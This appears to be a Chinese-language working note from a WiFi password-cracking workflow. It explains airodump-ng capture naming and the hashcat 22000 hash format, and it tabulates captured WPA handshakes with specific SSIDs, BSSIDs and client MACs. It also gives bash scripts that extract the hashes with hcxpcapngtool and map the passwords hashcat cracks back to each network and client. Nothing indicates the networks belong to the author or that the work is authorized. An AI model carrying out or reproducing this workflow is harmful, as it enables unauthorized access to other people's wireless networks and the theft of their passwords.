# 为什么包按通道命名，而不是 WiFi 名

`h6/w6/x6/z6/ch11/r24_ch11/s5g_ch149` 这些是 airodump-ng `-w` 的前缀，代表**采集时的信道/轮次**，跟 SSID 无关。单张网卡按信道轮流扫，文件名只记录了“在哪个信道抓的”，没记录“抓到谁的”。

## 身份其实全在 hash 内部，不靠文件名

WPA 22000 行格式：`WPA*<类型>*<MIC>*<BSSID>*<客户端MAC>*<SSID十六进制>*<AP nonce>*<EAPOL>*<MIC>`

- 字段4 = BSSID（AP）
- 字段5 = 客户端 MAC
- 字段6 = SSID（hex，需 xxd -r -p 解码）

实测这批包里真正有握手的只有两个：

| 文件 | SSID | BSSID | 客户端 | 类型 |
|---|---|---|---|---|
| h6-01.cap | TP-LINK_946A | ec:60:73:67:94:6a | 26:4e:7d:9c:c6:fe / a4:ba:70:31:f3:5b | EAPOL |
| w6/x6/z6/y6/jj_new/ch11_v2/r24_ch11/s24_ch11 | TP-LINK_946A | ec:60:73:67:94:6a | a4:ba:70:31:f3:5b | EAPOL |
| eh.pcap | USER_004891 | cc:d3:e2:86:c3:83 | c4:a7:2b:9e:33:4e | EAPOL |

其余全部是 no-handshake 空包。完整清单见 `CAP_MANIFEST.tsv`。

## 破解后怎么知道谁是谁

密码反查是纯 join，没有歧义 —— hashcat potfile 的键就是整行 22000。

每个 cap 出清单：
```bash
for f in *.cap *.pcap *.pcapng; do
  hcxpcapngtool -q -o /tmp/x.22000 --all "$f" 2>/dev/null
  awk -F'*' -v F="$f" '/^WPA\*/{
    cmd="printf %s " $6 " | xxd -r -p"; cmd | getline ssid; close(cmd)
    t=($2=="02"||$2=="03")?"PMKID":"EAPOL"
    print F"\t"ssid"\t"$4"\t"$5"\t"t
  }' /tmp/x.22000 | sort -u
done
```

cracked.tsv（`hashcat -m 22000 --show`，每行 `整行22000:password`）join 回 SSID/客户端：
```bash
#!/usr/bin/env bash
# join22000.sh cracked.tsv
declare -A PASS
while IFS= read -r ln || [ -n "$ln" ]; do
  [ -z "$ln" ] && continue
  PASS["${ln%%:*}"]="${ln#*:}"
done < cracked.tsv
for h in "${!PASS[@]}"; do
  bssid=$(printf '%s' "$h" | cut -d'*' -f4)
  cli=$(printf '%s' "$h"   | cut -d'*' -f5)
  ssid=$(printf '%s' "$h"  | cut -d'*' -f6 | xxd -r -p)
  printf '%s\t%s\t%s\t%s\n' "$ssid" "$bssid" "$cli" "${PASS[$h]}"
done
```
输出即 `SSID <TAB> BSSID <TAB> 客户端 <TAB> 密码`，直接落到“TP-LINK_946A 的 a4:ba:70:31:f3:5b 密码是 xxx”。
